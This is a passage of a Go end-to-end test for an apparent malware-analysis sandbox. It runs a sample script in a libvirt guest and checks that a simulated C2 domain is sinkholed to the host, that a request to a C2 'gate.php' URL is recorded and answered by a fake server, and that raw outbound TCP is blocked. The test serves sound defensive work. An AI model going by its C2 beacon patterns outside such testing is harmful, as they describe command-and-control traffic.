	ui("click Run sample", chromedp.Click(chromedp.ID("b-run")), outHas("Running offline.zip", 3*time.Minute))
	getState()
	run.Session = state.Session
	waitForLong(t, 90*time.Second, "the offline session start", func() bool { return view() && len(v.Tree) > 0 }, diag)
	screen()
	time.Sleep(6 * time.Second)
	typeLine("sh Desktop/temp/offline.sh", 3*time.Second)
	drop := func(path string) string {
		c := has(v.File, func(c analysis.Card) bool { return field(c, "Path") == path && c.Download != "" })
		if c == nil {
			return ""
		}
		r, err := http.Get(lvUI + "/api/sessions/" + run.Session + "/drops/" + c.Download)
		if err != nil {
			return ""
		}
		defer r.Body.Close()
		b, _ := io.ReadAll(r.Body)
		return string(b)
	}
	offChecks := map[string]func() bool{
		"DNS answered with the host": func() bool {
			return has(v.DNS, func(c analysis.Card) bool {
				return strings.TrimSuffix(field(c, "Name"), ".") == offC2 && strings.Contains(c.Summary, lvHostIP)
			}) != nil
		},
		"C2 request recorded": func() bool {
			return has(v.HTTP, func(c analysis.Card) bool { return strings.Contains(c.Summary, "http://"+offC2+"/gate.php") }) != nil
		},
		"guest resolved the C2 to the host": func() bool { return strings.HasPrefix(drop("/tmp/offline-dns.txt"), lvHostIP+" ") },
		"guest got Cherry's page":           func() bool { return strings.Contains(drop("/tmp/offline-http.txt"), "It works.") },
		"raw TCP out was blocked":           func() bool { return strings.HasPrefix(drop("/tmp/offline-tcp.txt"), "blocked") },
	}
	offMissing := func() []string {
		var m []string
		for name, ok := range offChecks {
			if !ok() {
				m = append(m, name)
			}
		}
		return m
	}
	waitForLong(t, 2*time.Minute, "every offline check", func() bool { return view() && len(offMissing()) == 0 }, func() string {
		shot("libvirt-4-offline-timeout")
		return fmt.Sprintf("missing %v; tcp file %q\n%s", offMissing(), drop("/tmp/offline-tcp.txt"), diag())
	})
	shot("libvirt-4-offline-done")
	ui("Activity tab: the offline run", tab("activity"))
	time.Sleep(2 * pace)
	ui("Run tab: click Stop VM", tab("run"), chromedp.Click(chromedp.ID("b-stop")), outHas("Stopping VM for", time.Minute))
	t.Logf("offline run: C2 lookup sinkholed to %s, request answered by Cherry, raw TCP blocked", lvHostIP)
}
